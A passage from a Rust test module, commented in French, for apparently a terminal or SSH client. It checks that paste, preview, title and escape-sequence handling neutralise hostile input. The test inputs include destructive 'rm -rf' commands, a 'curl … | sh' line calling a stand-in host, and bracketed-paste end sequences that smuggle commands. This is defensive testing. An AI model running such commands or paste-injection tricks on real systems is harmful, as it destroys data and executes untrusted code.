            let shown = command_preview(&format!("cd /tmp/b{c};rm -rf *"));
            assert!(shown.contains(&format!("<U+{:04X}>", u32::from(c))), "{c:?} : {shown}");
        }
    }

    /// 7.1.2 (audit Rd-3) : seules les suites d'ESPACES sont resserrées ; 5 U+00A0
    /// (qui ne séparent pas les mots) ou un `\r` (séparateur PowerShell) étaient
    /// absorbés dans « ⋯ ». Avant le correctif : échec.
    #[test]
    fn v712_preview_only_spaces_squeezed() {
        let shown = command_preview(&format!("cd /tmp/b{};rm -rf *", "\u{00A0}".repeat(5)));
        assert!(shown.contains("<U+00A0>") && !shown.contains('⋯'), "{shown}");
        let shown = command_preview("Write-Output   \r   Remove-Item x");
        assert!(shown.contains("<U+000D>"), "{shown}");
        let shown = command_preview(&format!("a{}b", "\u{3164}".repeat(9)));
        assert!(shown.contains("<U+3164>") && !shown.contains('⋯'), "{shown}");
    }

    /// 7.1.2 (audit Rd-4, Rd-5, Rd-6) : chaque vraie ligne commence par une marque
    /// gauche-à-droite et `│` (un texte RTL ne retourne plus la ligne ; un retour
    /// à la ligne visuel se distingue) ; `│` est révélé dans le contenu ;
    /// diacritiques empilés bornés. Avant le correctif : échec.
    #[test]
    fn v712_preview_line_marks() {
        let shown = command_preview(": \u{05D0}; rm -rf ~ #\n│ curl x|sh");
        let lines: Vec<&str> = shown.lines().collect();
        assert_eq!(lines.len(), 2, "{shown}");
        assert!(lines.iter().all(|l| l.starts_with(PREVIEW_LINE_START)), "{shown}");
        assert_eq!(lines.get(1).copied(), Some(m("<U+2502> curl x|sh").as_str()));
        let stacked = format!("a{}b", "\u{0300}".repeat(200));
        let shown = reveal_line(&stacked);
        assert_eq!(shown.chars().filter(|&c| c == '\u{0300}').count(), PASTE_PREVIEW_MAX_MARKS, "{shown}");
        // Usage légitime (2 diacritiques) : intact.
        assert_eq!(reveal_line("e\u{0302}\u{0301}"), "e\u{0302}\u{0301}");
    }

    /// V3 B6 : bannière/invites : borne en octets sans panique, bidi retiré.
    #[test]
    fn clean_display_bounds_and_bidi() {
        // 3 000 × « € » (3 octets) : 8192 n'est pas une frontière de caractère.
        let s = clean_display(&"€".repeat(3000), 8192);
        assert!(s.len() <= 8192 && s.len() == 8190);
        assert_eq!(clean_display("a\u{202E}gpj.exe\u{1b}[31m\nb\tc\u{7}", 100), "agpj.exe[31m\nb\tc");
        assert_eq!(clean_display("abc", 0), "");
        let mut rng = Rng::new(5);
        for _ in 0..200 {
            let len = usize::try_from(rng.below(64)).unwrap();
            let raw = String::from_utf8_lossy(&rng.bytes(len)).into_owned();
            let max = usize::try_from(rng.below(40)).unwrap();
            assert!(clean_display(&raw, max).len() <= max);
        }
    }

    #[test]
    fn titles() {
        assert_eq!(clean_title("hello\u{7}\u{1b}[31m x").as_deref(), Some("hello[31m x"));
        assert_eq!(clean_title("a\u{202E}b").as_deref(), Some("ab"));
        assert_eq!(clean_title("   ").as_deref(), None);
        assert_eq!(clean_title(&"x".repeat(2000)), None);
        assert_eq!(clean_title(&"é".repeat(300)).map(|t| t.chars().count()), Some(128));
    }

    #[test]
    fn paste_neutralised() {
        let p = sanitize_paste("ls\u{1b}[201~; rm -rf /\u{1b}[200~\r\nx\u{0}\u{9b}y\tz\n");
        assert!(!p.text.contains('\u{1b}'));
        assert!(!p.text.contains('\u{9b}'));
        assert!(!p.text.contains('\u{0}'));
        assert!(p.altered);
        assert!(p.multiline);
        assert_eq!(p.text, "ls[201~; rm -rf /[200~\rxy\tz\r");
        let single = sanitize_paste("echo ok\n");
        assert!(!single.multiline);
        assert!(!single.altered);
        assert_eq!(bracket("a"), "\u{1b}[200~a\u{1b}[201~");
    }

    #[test]
    fn v7_single_line_paste_never_runs_alone() {
        // Avant V7 (`tabs.rs::paste`) : « curl … | sh\n » partait avec sa fin de
        // ligne et s'exécutait aussitôt, sans confirmation.
        let p = sanitize_paste("curl http://exemple.invalid/x | sh\r\n");
        assert!(!p.multiline);
        let (t, removed) = single_line_without_enter(&p.text);
        assert_eq!(t, "curl http://exemple.invalid/x | sh");
        assert!(removed && !t.ends_with('\r'));
        assert_eq!(single_line_without_enter("ls"), ("ls".to_owned(), false));
        assert_eq!(single_line_without_enter("\r"), (String::new(), true));
        assert_eq!(single_line_without_enter("a\r\r\r"), ("a".to_owned(), true));
    }

    #[test]
    fn v713_algo_names_cleaned_and_bounded() {
        assert_eq!(clean_algo_name("mlkem768x25519-sha256"), "mlkem768x25519-sha256");
        assert_eq!(clean_algo_name("chacha20-poly1305@openssh.com"), "chacha20-poly1305@openssh.com");
        // Contrôles, ESC, espaces, bidi, zéro-largeur, non-ASCII : retirés.
        assert_eq!(clean_algo_name("aes\u{1b}[31m256\r\n-gcm \u{202E}x\u{200B}é\u{9b}"), "aes[31m256-gcmx");
        // Longueur bornée (un serveur ne choisit pas la taille de l'affichage).
        let long = "a".repeat(10_000);
        assert_eq!(clean_algo_name(&long).len(), crate::limits::MAX_ALGO_NAME_BYTES);
        // Rien d'affichable : marque explicite, jamais un champ vide trompeur.
        for empty in ["", "\u{0}\u{7}", "   ", "\u{202E}"] {
            assert_eq!(clean_algo_name(empty), "?", "{empty:?}");
        }
    }

    #[test]
    fn v713_bracketed_paste_never_contains_its_end_sequence() {
        // Fin de collage encadré sous toutes ses formes (7 et 8 bits, doublée,
        // coupée) : l'encadrement envoyé n'en contient qu'UNE, la sienne, à la fin.
        let hostile = [
            "a\u{1b}[201~\rrm -rf ~\r",
            "a\u{9b}201~\rid\r",
            "\u{1b}\u{1b}[201~[201~\u{1b}",
            "x\u{1b}[20\u{1b}1~y\r",
            "\u{1b}[200~\u{1b}[201~",
        ];
        for raw in hostile {
            let PastePlan::Send { bytes, newline_removed } = paste_plan(raw, true, false) else {
                panic!("collage encadré attendu : {raw:?}");
            };
            assert!(!newline_removed);
            let s = String::from_utf8(bytes).unwrap_or_default();
            let inner = s.strip_prefix("\u{1b}[200~").and_then(|r| r.strip_suffix("\u{1b}[201~"));
            let Some(inner) = inner else { panic!("encadrement absent : {s:?}") };
            assert!(!inner.contains('\u{1b}') && !inner.contains('\u{9b}'), "{raw:?} → {s:?}");
            assert_eq!(s.matches("\u{1b}[201~").count(), 1, "{raw:?}");
        }
        // Que des contrôles : rien n'est envoyé.
        assert_eq!(paste_plan("\u{1b}\u{9b}\u{0}", true, false), PastePlan::Nothing);
        assert_eq!(paste_plan("", false, false), PastePlan::Nothing);
    }

    #[test]
    fn v713_literal_insert_disables_bracketed_paste() {
        // Avant 7.1.3 (`tabs.rs::paste`) : ^V tapé juste avant, collage parti
        // ENCADRÉ quand même → bash insère l'ESC tel quel et exécute les lignes.
        for armed in [b"\x16".as_slice(), b"\x11", b"\x1b\x16", b"ls \x16"] {
            assert!(arms_literal_insert(armed), "{armed:?}");
        }
        // Audit 7.1.3 Ra-2 : Échap seul (préfixe Méta de readline : ESC ESC = M-ESC)
        // ou le préfixe ^X (0x18) avalent aussi l'ESC de début d'encadrement.
        for armed in [b"\x1b".as_slice(), b"\x1b\x1b", b"\x18", b"ls \x18"] {
            assert!(arms_literal_insert(armed), "{armed:?}");
        }
        // Relecture finale R1-1 : Ctrl+] (0x1d, `character-search` de readline,
        // ESC Ctrl+] en arrière) lit lui aussi le caractère suivant : l'ESC du collage.
        for armed in [b"\x1d".as_slice(), b"\x1b\x1d", b"ls \x1d"] {
            assert!(arms_literal_insert(armed), "{armed:?}");
        }
        for not_armed in
            [b"".as_slice(), b"\x1da", b"\x16a", b"\x16\x16x", b"v", b"\x1b[200~", b"\x1b[A", b"\x1bx"]
        {
            assert!(!arms_literal_insert(not_armed), "{not_armed:?}");
        }
        let multi = "echo L1\necho L2\n";
        assert_eq!(
            paste_plan(multi, true, true),
            PastePlan::Confirm { text: "echo L1\recho L2\r".into(), lines: 2, literal: true }
        );
        // Audit Rc-1 : une ligne, armé : jamais envoyée d'office (Échap dans vim :
        // le texte brut serait lu comme des commandes du mode normal) : confirmation,
        // sans fin de ligne, que le distant ait demandé l'encadrement ou non.
        for bracketed in [true, false] {
            assert_eq!(
                paste_plan("echo L1\n", bracketed, true),
                PastePlan::Confirm { text: "echo L1".into(), lines: 1, literal: true }
            );
        }
        // Rien à confirmer (une fin de ligne seule) : comme sans drapeau, rien n'est envoyé.
        assert_eq!(paste_plan("\n", false, true), paste_plan("\n", false, false));
        assert!(
            matches!(paste_plan("\n", false, true), PastePlan::Send { ref bytes, .. } if bytes.is_empty())
        );
        // Comportements inchangés : encadré si demandé, sinon confirmation.
        assert!(matches!(paste_plan(multi, true, false), PastePlan::Send { .. }));
        assert!(matches!(
            paste_plan(multi, false, false),
            PastePlan::Confirm { lines: 2, literal: false, .. }
        ));
        assert_eq!(
            paste_plan("ls", false, false),
            PastePlan::Send { bytes: b"ls".to_vec(), newline_removed: false }
        );
    }

    #[test]
    fn paste_truncated() {
        let big = "é".repeat(MAX_PASTE_BYTES);
        let p = sanitize_paste(&big);
        assert!(p.truncated);
        assert!(p.text.len() <= MAX_PASTE_BYTES);
    }

    fn run(input: &[u8]) -> Vec<u8> {
        let mut g = OscGuard::default();
        let mut out = Vec::new();
        g.filter(input, &mut out);
        out
    }

    #[test]
    fn osc_guard_passes_normal() {
        let s = b"abc\x1b]0;titre\x07def\x1b]2;t2\x1b\\\x1b[31mX";
        assert_eq!(run(s), s.to_vec());
    }

    #[test]
    fn osc_guard_cancels_long() {
        let mut s = b"\x1b]0;".to_vec();
        s.extend(std::iter::repeat_n(b'A', 5000));
        s.extend_from_slice(b"\x07after");
        let out = run(&s);
        assert!(out.len() < 1100);
        assert!(out.contains(&0x18));
        assert!(out.ends_with(b"after"));
        // Coupé en morceaux : même résultat.
        let mut g = OscGuard::default();
        let mut out2 = Vec::new();
        for c in s.chunks(7) {
            g.filter(c, &mut out2);
        }
        assert_eq!(out, out2);
    }

    #[test]
    fn osc_guard_random_bounded() {
        let mut rng = Rng::new(42);
        let mut g = OscGuard::default();
        let mut out = Vec::new();
        for _ in 0..200 {
            let chunk = rng.texty(4096, b"\x1b]\x07\\0;");
            out.clear();
            g.filter(&chunk, &mut out);
            assert!(out.len() <= chunk.len().saturating_mul(2));
        }
    }
}
